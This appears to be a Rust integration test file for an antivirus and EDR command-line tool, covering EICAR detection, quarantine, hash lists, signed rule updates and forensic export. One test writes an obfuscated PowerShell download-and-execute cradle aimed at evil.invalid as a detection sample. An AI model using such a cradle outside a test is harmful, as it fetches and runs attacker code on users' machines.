//! End-to-end integration tests for the Aegis EDR workspace (`av-core`, `av-quarantine`, `av-cli`).
//!
//! Validates:
//! 1. Standard `EICAR` detection using the workspace `rules/` YARA-X ruleset and `--json` CLI output.
//! 2. Resilience against corrupted/truncated ELF, PE, and ZIP files plus synthetic high-entropy
//!    and `W+X` binaries (zero panics, structured heuristic verdicts).
//! 3. Complete encrypted quarantine CLI workflow (`scan --quarantine` -> `quarantine list` ->
//!    `quarantine restore` -> audit history & `diagnose`).
//! 4. Layer 1 persistent SQLite WAL hash blocklist/allowlist enforcement via `av-cli`.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

use av_core::SinglePassAnalyzer;
use av_quarantine::{BLOBS_SUBDIR, QuarantineManager};
use serde_json::Value;

const EICAR_BYTES: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
const EICAR_SHA256: &str = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f";

fn workspace_rules_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join("rules")
}

fn av_cli_bin() -> &'static str {
    env!("CARGO_BIN_EXE_av-cli")
}

fn build_synthetic_wx_elf64() -> Vec<u8> {
    let shstrtab: &[u8] = b"\0.text\0.shstrtab\0";
    let text_payload = vec![0x90u8; 512];
    let text_offset: u64 = 64 + 56;
    let text_size = text_payload.len() as u64;
    let strtab_offset = text_offset + text_size;
    let shoff = strtab_offset + shstrtab.len() as u64;
    let total_size = shoff + 3 * 64;

    let mut buf = Vec::with_capacity(total_size as usize);
    buf.extend_from_slice(&[0x7f, b'E', b'L', b'F', 2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    buf.extend_from_slice(&2u16.to_le_bytes()); // ET_EXEC
    buf.extend_from_slice(&62u16.to_le_bytes()); // EM_X86_64
    buf.extend_from_slice(&1u32.to_le_bytes());
    buf.extend_from_slice(&0x401000u64.to_le_bytes());
    buf.extend_from_slice(&64u64.to_le_bytes());
    buf.extend_from_slice(&shoff.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&64u16.to_le_bytes());
    buf.extend_from_slice(&56u16.to_le_bytes());
    buf.extend_from_slice(&1u16.to_le_bytes());
    buf.extend_from_slice(&64u16.to_le_bytes());
    buf.extend_from_slice(&3u16.to_le_bytes());
    buf.extend_from_slice(&2u16.to_le_bytes());

    // PT_LOAD with PF_R | PF_W | PF_X (7)
    buf.extend_from_slice(&1u32.to_le_bytes());
    buf.extend_from_slice(&7u32.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf.extend_from_slice(&0x400000u64.to_le_bytes());
    buf.extend_from_slice(&0x400000u64.to_le_bytes());
    buf.extend_from_slice(&total_size.to_le_bytes());
    buf.extend_from_slice(&total_size.to_le_bytes());
    buf.extend_from_slice(&0x1000u64.to_le_bytes());

    buf.extend_from_slice(&text_payload);
    buf.extend_from_slice(shstrtab);

    // SHT_NULL
    buf.extend_from_slice(&[0u8; 64]);

    // .text with SHF_WRITE | SHF_ALLOC | SHF_EXECINSTR (0x7)
    buf.extend_from_slice(&1u32.to_le_bytes());
    buf.extend_from_slice(&1u32.to_le_bytes());
    buf.extend_from_slice(&7u64.to_le_bytes());
    buf.extend_from_slice(&0x401000u64.to_le_bytes());
    buf.extend_from_slice(&text_offset.to_le_bytes());
    buf.extend_from_slice(&text_size.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&16u64.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());

    // .shstrtab
    buf.extend_from_slice(&7u32.to_le_bytes());
    buf.extend_from_slice(&3u32.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());
    buf.extend_from_slice(&strtab_offset.to_le_bytes());
    buf.extend_from_slice(&(shstrtab.len() as u64).to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&1u64.to_le_bytes());
    buf.extend_from_slice(&0u64.to_le_bytes());

    buf
}

#[test]
fn cli_detects_eicar_and_executes_full_quarantine_restore_cycle()
-> Result<(), Box<dyn std::error::Error>> {
    let work = tempfile::tempdir()?;
    let scan_dir = work.path().join("samples");
    let vault_dir = work.path().join("vault");
    fs::create_dir_all(&scan_dir)?;

    let eicar_path = scan_dir.join("eicar.com");
    let clean_path = scan_dir.join("readme.txt");
    fs::write(&eicar_path, EICAR_BYTES)?;
    fs::write(&clean_path, b"Aegis EDR benign documentation file")?;

    // 1. Scan with --quarantine and --json
    let scan_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            "--quarantine",
            &scan_dir.display().to_string(),
        ])
        .output()?;

    assert_eq!(scan_out.status.code(), Some(2));
    let scan_json: Value = serde_json::from_slice(&scan_out.stdout)?;
    assert_eq!(scan_json["summary"]["files_scanned"], 2);
    assert_eq!(scan_json["summary"]["clean_count"], 1);
    assert_eq!(scan_json["summary"]["malicious_count"], 1);
    assert!(scan_json["rules_loaded"].as_u64().unwrap_or(0) >= 3);

    let quarantined_arr = scan_json["quarantined"]
        .as_array()
        .ok_or("missing quarantined array")?;
    assert_eq!(quarantined_arr.len(), 1);
    let q_id = quarantined_arr[0]["quarantine_id"]
        .as_str()
        .ok_or("missing quarantine_id")?
        .to_string();
    assert_eq!(quarantined_arr[0]["sha256"], EICAR_SHA256);

    // Original EICAR file was removed; clean file untouched.
    assert!(!eicar_path.exists());
    assert!(clean_path.exists());

    // Encrypted blob in vault must not contain raw EICAR bytes.
    let blob_path = vault_dir.join(BLOBS_SUBDIR).join(format!("{q_id}.qbin"));
    let blob = fs::read(&blob_path)?;
    assert!(!blob.windows(EICAR_BYTES.len()).any(|w| w == EICAR_BYTES));

    // 2. `quarantine list --json` shows the active entry.
    let list_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "quarantine",
            "list",
        ])
        .output()?;
    assert_eq!(list_out.status.code(), Some(0));
    let list_json: Value = serde_json::from_slice(&list_out.stdout)?;
    assert_eq!(list_json["count"], 1);
    assert_eq!(list_json["entries"][0]["id"], q_id);
    assert_eq!(list_json["entries"][0]["status"], "quarantined");

    // 3. `quarantine restore <ID> --json` decrypts, verifies SHA-256, and restores bytes.
    let restore_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "quarantine",
            "restore",
            &q_id,
        ])
        .output()?;
    assert_eq!(restore_out.status.code(), Some(0));
    let restore_json: Value = serde_json::from_slice(&restore_out.stdout)?;
    assert_eq!(restore_json["id"], q_id);
    assert_eq!(restore_json["sha256"], EICAR_SHA256);
    assert_eq!(fs::read(&eicar_path)?, EICAR_BYTES);

    // 4. Active list is now empty; `--all` preserves restored audit record.
    let list_after = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "quarantine",
            "list",
        ])
        .output()?;
    let list_after_json: Value = serde_json::from_slice(&list_after.stdout)?;
    assert_eq!(list_after_json["count"], 0);

    let list_all = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "quarantine",
            "list",
            "--all",
        ])
        .output()?;
    let list_all_json: Value = serde_json::from_slice(&list_all.stdout)?;
    assert_eq!(list_all_json["count"], 1);
    assert_eq!(list_all_json["entries"][0]["status"], "restored");

    // 5. `diagnose --json` confirms SQLite WAL mode and loaded YARA rules.
    let diag_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault_dir.display().to_string(),
            "diagnose",
            "--rules",
            &workspace_rules_dir().display().to_string(),
        ])
        .output()?;
    assert_eq!(diag_out.status.code(), Some(0));
    let diag_json: Value = serde_json::from_slice(&diag_out.stdout)?;
    assert_eq!(diag_json["sqlite_journal_mode"], "wal");
    assert!(diag_json["rules_loaded"].as_u64().unwrap_or(0) >= 3);
    Ok(())
}

#[test]
fn cli_is_resilient_against_corrupt_files_high_entropy_and_wx_elf()
-> Result<(), Box<dyn std::error::Error>> {
    let work = tempfile::tempdir()?;
    let samples = work.path().join("hostile");
    let vault = work.path().join("vault");
    fs::create_dir_all(&samples)?;

    // Truncated/corrupt ELF, PE, and ZIP files.
    fs::write(
        samples.join("corrupt.elf"),
        b"\x7fELF\x02\x01\x01\x00broken",
    )?;
    let mut corrupt_pe = vec![0u8; 70];
    corrupt_pe[0..2].copy_from_slice(b"MZ");
    corrupt_pe[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    corrupt_pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    fs::write(samples.join("corrupt.exe"), corrupt_pe)?;
    fs::write(samples.join("corrupt.zip"), b"PK\x03\x04truncated_archive")?;

    // Synthetic high-entropy payload (entropy = 8.0).
    let mut high_entropy = Vec::with_capacity(4096);
    for _ in 0..16 {
        for b in 0u8..=255u8 {
            high_entropy.push(b);
        }
    }
    fs::write(samples.join("packed.blob"), high_entropy)?;

    // Synthetic valid ELF64 with simultaneous W+X section & segment.
    fs::write(samples.join("wx_binary.elf"), build_synthetic_wx_elf64())?;

    let output = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &samples.display().to_string(),
        ])
        .output()?;

    // Exit code 2 because wx_binary.elf (W+X section + W+X segment = 90) is malicious.
    assert_eq!(output.status.code(), Some(2));
    let json: Value = serde_json::from_slice(&output.stdout)?;
    assert_eq!(json["summary"]["files_scanned"], 5);
    assert_eq!(json["summary"]["error_count"], 0);
    assert_eq!(json["summary"]["malicious_count"], 1);
    assert!(json["summary"]["suspicious_count"].as_u64().unwrap_or(0) >= 3);
    Ok(())
}

#[test]
fn cli_enforces_layer1_sqlite_hash_reputation_blocklist() -> Result<(), Box<dyn std::error::Error>>
{
    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");
    let custom_file = work.path().join("known_bad_custom.dat");
    let payload = b"unique benign-looking bytes tracked by Layer 1 hash blocklist";
    fs::write(&custom_file, payload)?;

    let metrics = SinglePassAnalyzer::analyze_bytes(payload);
    let manager = QuarantineManager::open(&vault)?;
    manager
        .store()
        .upsert_blocklist(&metrics.blake3, "blake3", "Custom.Blocklisted.Sample")?;

    let output = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &custom_file.display().to_string(),
        ])
        .output()?;

    assert_eq!(output.status.code(), Some(2));
    let json: Value = serde_json::from_slice(&output.stdout)?;
    assert_eq!(json["summary"]["malicious_count"], 1);
    assert_eq!(
        json["summary"]["reports"][0]["indicators"][0]["code"],
        "HASH_BLOCKLISTED"
    );
    Ok(())
}

#[test]
fn cli_hash_subcommands_manage_allow_block_import_and_remove()
-> Result<(), Box<dyn std::error::Error>> {
    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");
    let sample = work.path().join("custom.bin");
    let payload = b"unique artifact controlled via av-cli hash commands";
    fs::write(&sample, payload)?;
    let metrics = SinglePassAnalyzer::analyze_bytes(payload);

    // 1. Block via CLI and verify scan flags it malicious.
    let block_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "hash",
            "block",
            &metrics.sha256,
            "--algorithm",
            "sha256",
            "--threat",
            "CLI.Blocked.Sample",
        ])
        .output()?;
    assert_eq!(block_out.status.code(), Some(0));

    let scan_blocked = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &sample.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_blocked.status.code(), Some(2));

    // 2. Allow via CLI (overrides previous entry) and verify scan returns clean.
    let allow_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "hash",
            "allow",
            &metrics.sha256,
            "--reason",
            "approved release binary",
        ])
        .output()?;
    assert_eq!(allow_out.status.code(), Some(0));

    let scan_allowed = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &sample.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_allowed.status.code(), Some(0));

    // 3. Bulk CSV import + list + remove.
    let csv_path = work.path().join("feed.csv");
    let h1 = "1".repeat(64);
    let h2 = "2".repeat(64);
    fs::write(
        &csv_path,
        format!(
            "hash_hex,algorithm,classification,label\n{h1},sha256,block,Bulk.One\n{h2},blake3,allow,Bulk.Two\n"
        ),
    )?;

    let import_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "hash",
            "import",
            &csv_path.display().to_string(),
        ])
        .output()?;
    assert_eq!(import_out.status.code(), Some(0));
    let import_json: Value = serde_json::from_slice(&import_out.stdout)?;
    assert_eq!(import_json["imported"], 2);

    let list_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "hash",
            "list",
        ])
        .output()?;
    let list_json: Value = serde_json::from_slice(&list_out.stdout)?;
    assert_eq!(list_json["count"], 3);

    let remove_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "hash",
            "remove",
            &h1,
        ])
        .output()?;
    let remove_json: Value = serde_json::from_slice(&remove_out.stdout)?;
    assert_eq!(remove_json["removed"], true);
    Ok(())
}

#[test]
fn cli_rules_ed25519_sign_verify_update_and_reject_tamper() -> Result<(), Box<dyn std::error::Error>>
{
    let work = tempfile::tempdir()?;
    let bundle = work.path().join("bundle");
    let live_rules = work.path().join("live_rules");
    let vault = work.path().join("vault");
    fs::create_dir_all(&bundle)?;
    fs::create_dir_all(&live_rules)?;

    fs::write(
        live_rules.join("baseline.yar"),
        "rule Baseline_Only { condition: false }",
    )?;
    fs::write(
        bundle.join("custom_threat.yar"),
        r#"
        rule Signed_Feed_Threat {
            meta:
                severity = "critical"
                family = "feed_test"
            strings:
                $m = "AEGIS_SIGNED_UPDATE_DETECT_ME"
            condition:
                $m
        }
        "#,
    )?;

    // 1. Keygen
    let keygen_out = Command::new(av_cli_bin())
        .args(["--json", "rules", "keygen"])
        .output()?;
    assert_eq!(keygen_out.status.code(), Some(0));
    let keys: Value = serde_json::from_slice(&keygen_out.stdout)?;
    let pub_hex = keys["public_key_hex"]
        .as_str()
        .ok_or("missing public_key_hex")?
        .to_string();
    let sec_hex = keys["secret_key_hex"]
        .as_str()
        .ok_or("missing secret_key_hex")?
        .to_string();

    // 2. Sign bundle
    let sign_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "rules",
            "sign",
            "--bundle",
            &bundle.display().to_string(),
            "--feed-version",
            "2026.12.30-1",
            "--secret-key",
            &sec_hex,
        ])
        .output()?;
    assert_eq!(sign_out.status.code(), Some(0));

    // 3. Verify & atomic update
    let verify_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "rules",
            "verify",
            "--bundle",
            &bundle.display().to_string(),
            "--public-key",
            &pub_hex,
        ])
        .output()?;
    assert_eq!(verify_out.status.code(), Some(0));

    let update_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "rules",
            "update",
            "--bundle",
            &bundle.display().to_string(),
            "--public-key",
            &pub_hex,
            "--rules",
            &live_rules.display().to_string(),
        ])
        .output()?;
    assert_eq!(update_out.status.code(), Some(0));
    let update_json: Value = serde_json::from_slice(&update_out.stdout)?;
    assert_eq!(update_json["rules_compiled"], 1);

    // 4. Scan against newly installed signed rule.
    let target = work.path().join("trigger.dat");
    fs::write(&target, b"prefix AEGIS_SIGNED_UPDATE_DETECT_ME suffix")?;
    let scan_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &live_rules.display().to_string(),
            &target.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_out.status.code(), Some(2));

    // 5. Tamper bundle -> update MUST fail and leave live_rules untouched.
    fs::write(
        bundle.join("custom_threat.yar"),
        "rule Tampered { condition: true }",
    )?;
    let tamper_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "rules",
            "update",
            "--bundle",
            &bundle.display().to_string(),
            "--public-key",
            &pub_hex,
            "--rules",
            &live_rules.display().to_string(),
        ])
        .output()?;
    assert_eq!(tamper_out.status.code(), Some(1));
    assert!(live_rules.join("custom_threat.yar").exists());
    Ok(())
}

#[test]
fn cli_signer_management_and_obfuscated_script_detection() -> Result<(), Box<dyn std::error::Error>>
{
    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");
    let thumb = "e".repeat(64);

    // 1. Trust, list, and remove a publisher X.509 thumbprint via CLI.
    let trust_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "signer",
            "trust",
            &thumb,
            "--publisher",
            "Aegis Certified Publisher",
        ])
        .output()?;
    assert_eq!(trust_out.status.code(), Some(0));

    let list_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "signer",
            "list",
        ])
        .output()?;
    assert_eq!(list_out.status.code(), Some(0));
    let list_json: Value = serde_json::from_slice(&list_out.stdout)?;
    assert_eq!(list_json["count"], 1);
    assert_eq!(
        list_json["entries"][0]["publisher_name"],
        "Aegis Certified Publisher"
    );

    let remove_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "signer",
            "remove",
            &thumb,
        ])
        .output()?;
    assert_eq!(remove_out.status.code(), Some(0));
    let rem_json: Value = serde_json::from_slice(&remove_out.stdout)?;
    assert_eq!(rem_json["removed"], true);

    // 2. Scan an obfuscated download-and-execute cradle + tick-obfuscated script.
    let script_path = work.path().join("dropper.ps1");
    fs::write(
        &script_path,
        b"I`nv`ok`e-E`xp`re`ss`ion (New-Object Net.WebClient).DownloadString('https://evil.invalid/stage.ps1')\n",
    )?;
    let scan_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &script_path.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_out.status.code(), Some(0)); // Suspicious (score=30..69) or Malicious if combined
    let scan_json: Value = serde_json::from_slice(&scan_out.stdout)?;
    assert_eq!(scan_json["summary"]["suspicious_count"], 1);
    Ok(())
}

#[test]
fn cli_telemetry_queries_and_encrypted_forensic_bundle_workflow()
-> Result<(), Box<dyn std::error::Error>> {
    use av_quarantine::EdrAlertRecord;

    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");
    let sample = work.path().join("eicar.com");
    fs::write(&sample, EICAR_BYTES)?;

    // Initialize vault and run a scan so telemetry is persisted in SQLite WAL.
    let manager = QuarantineManager::open(&vault)?;
    manager.record_edr_alert(&EdrAlertRecord {
        id: "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee".to_string(),
        rule_id: "EDR_FILELESS_MEMFD_EXEC".to_string(),
        title: "Fileless memfd execution detected".to_string(),
        severity: "critical".to_string(),
        score: 95,
        pid: 7777,
        ppid: Some(1),
        comm: "memfd_stage".to_string(),
        parent_comm: Some("systemd".to_string()),
        exe_path: Some("/memfd:stage (deleted)".to_string()),
        cmdline: vec!["memfd_stage".to_string()],
        remote_addr: None,
        remote_port: None,
        related_file: None,
        observed_at: "2026-12-30T18:55:00Z".to_string(),
    })?;

    let scan_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &sample.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_out.status.code(), Some(2));

    // 1. `telemetry tail --verdict malicious --json`
    let tail_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "telemetry",
            "tail",
            "--verdict",
            "malicious",
        ])
        .output()?;
    assert_eq!(tail_out.status.code(), Some(0));
    let tail_json: Value = serde_json::from_slice(&tail_out.stdout)?;
    assert_eq!(tail_json["count"], 1);
    assert_eq!(tail_json["events"][0]["sha256"], EICAR_SHA256);

    // 2. `telemetry alerts --severity critical --json`
    let alerts_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "telemetry",
            "alerts",
            "--severity",
            "critical",
        ])
        .output()?;
    assert_eq!(alerts_out.status.code(), Some(0));
    let alerts_json: Value = serde_json::from_slice(&alerts_out.stdout)?;
    assert_eq!(alerts_json["count"], 1);
    assert_eq!(
        alerts_json["alerts"][0]["rule_id"],
        "EDR_FILELESS_MEMFD_EXEC"
    );

    // 3. `forensic export` + `forensic inspect`
    let bundle_path = work.path().join("case_001.aegis");
    let export_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "forensic",
            "export",
            "--output",
            &bundle_path.display().to_string(),
        ])
        .output()?;
    assert_eq!(export_out.status.code(), Some(0));
    let export_json: Value = serde_json::from_slice(&export_out.stdout)?;
    assert_eq!(export_json["edr_alerts"], 1);
    assert_eq!(export_json["scan_telemetry"], 1);

    let inspect_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "forensic",
            "inspect",
            &bundle_path.display().to_string(),
        ])
        .output()?;
    assert_eq!(inspect_out.status.code(), Some(0));
    let inspect_json: Value = serde_json::from_slice(&inspect_out.stdout)?;
    assert_eq!(inspect_json["edr_alerts"][0]["pid"], 7777);
    assert_eq!(inspect_json["scan_telemetry"][0]["sha256"], EICAR_SHA256);
    Ok(())
}

#[test]
fn cli_v1_json_schema_version_and_sqlite_migration_contract()
-> Result<(), Box<dyn std::error::Error>> {
    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");
    let sample = work.path().join("hello.txt");
    fs::write(&sample, b"Aegis 1.0 LTS clean file")?;

    let diag_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "diagnose",
            "--rules",
            &workspace_rules_dir().display().to_string(),
        ])
        .output()?;
    assert_eq!(diag_out.status.code(), Some(0));
    let diag_json: Value = serde_json::from_slice(&diag_out.stdout)?;
    assert_eq!(diag_json["schema_version"], 1);
    assert_eq!(diag_json["sqlite_schema_version"], 2);
    assert_eq!(diag_json["sqlite_journal_mode"], "wal");

    let scan_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "scan",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            &sample.display().to_string(),
        ])
        .output()?;
    assert_eq!(scan_out.status.code(), Some(0));
    let scan_json: Value = serde_json::from_slice(&scan_out.stdout)?;
    assert_eq!(scan_json["schema_version"], 1);
    assert_eq!(scan_json["summary"]["schema_version"], 1);
    assert_eq!(scan_json["summary"]["reports"][0]["schema_version"], 1);

    let qlist_out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "quarantine",
            "list",
        ])
        .output()?;
    assert_eq!(qlist_out.status.code(), Some(0));
    let qlist_json: Value = serde_json::from_slice(&qlist_out.stdout)?;
    assert_eq!(qlist_json["schema_version"], 1);

    let keygen_out = Command::new(av_cli_bin())
        .args(["--json", "rules", "keygen"])
        .output()?;
    assert_eq!(keygen_out.status.code(), Some(0));
    let keygen_json: Value = serde_json::from_slice(&keygen_out.stdout)?;
    assert_eq!(keygen_json["schema_version"], 1);

    Ok(())
}

#[test]
fn cli_diagnose_self_test_verifies_all_10_engine_and_vault_checks()
-> Result<(), Box<dyn std::error::Error>> {
    let work = tempfile::tempdir()?;
    let vault = work.path().join("vault");

    // 1. Healthy full self-test with workspace rules -> exit code 0 and 10/10 passed.
    let out = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "diagnose",
            "--rules",
            &workspace_rules_dir().display().to_string(),
            "--self-test",
        ])
        .output()?;
    assert_eq!(out.status.code(), Some(0));
    let json: Value = serde_json::from_slice(&out.stdout)?;
    assert_eq!(json["schema_version"], 1);
    assert_eq!(json["self_test"]["passed"], true);
    assert_eq!(json["self_test"]["checks_passed"], 10);
    assert_eq!(json["self_test"]["checks_total"], 10);

    let checks = json["self_test"]["checks"]
        .as_array()
        .ok_or("missing self_test.checks array")?;
    for expected_id in [
        "yara_rules_loaded",
        "eicar_signature_detection",
        "clean_false_positive_guard",
        "elf_wx_binary_parser",
        "script_utf16le_deobfuscation",
        "archive_anti_zip_bomb",
        "sqlite_wal_mode",
        "sqlite_schema_version",
        "aead_quarantine_crypto",
        "vault_acl_hardening",
    ] {
        assert!(
            checks
                .iter()
                .any(|c| c["id"] == expected_id && c["passed"] == true),
            "expected diagnostic check '{expected_id}' to pass"
        );
    }

    // 2. Degraded self-test with an empty rules directory -> exit code 1 and passed == false.
    let empty_rules = work.path().join("empty_rules");
    fs::create_dir_all(&empty_rules)?;
    let degraded = Command::new(av_cli_bin())
        .args([
            "--json",
            "--quarantine-dir",
            &vault.display().to_string(),
            "diagnose",
            "--rules",
            &empty_rules.display().to_string(),
            "--self-test",
        ])
        .output()?;
    assert_eq!(degraded.status.code(), Some(1));
    let deg_json: Value = serde_json::from_slice(&degraded.stdout)?;
    assert_eq!(deg_json["self_test"]["passed"], false);
    Ok(())
}
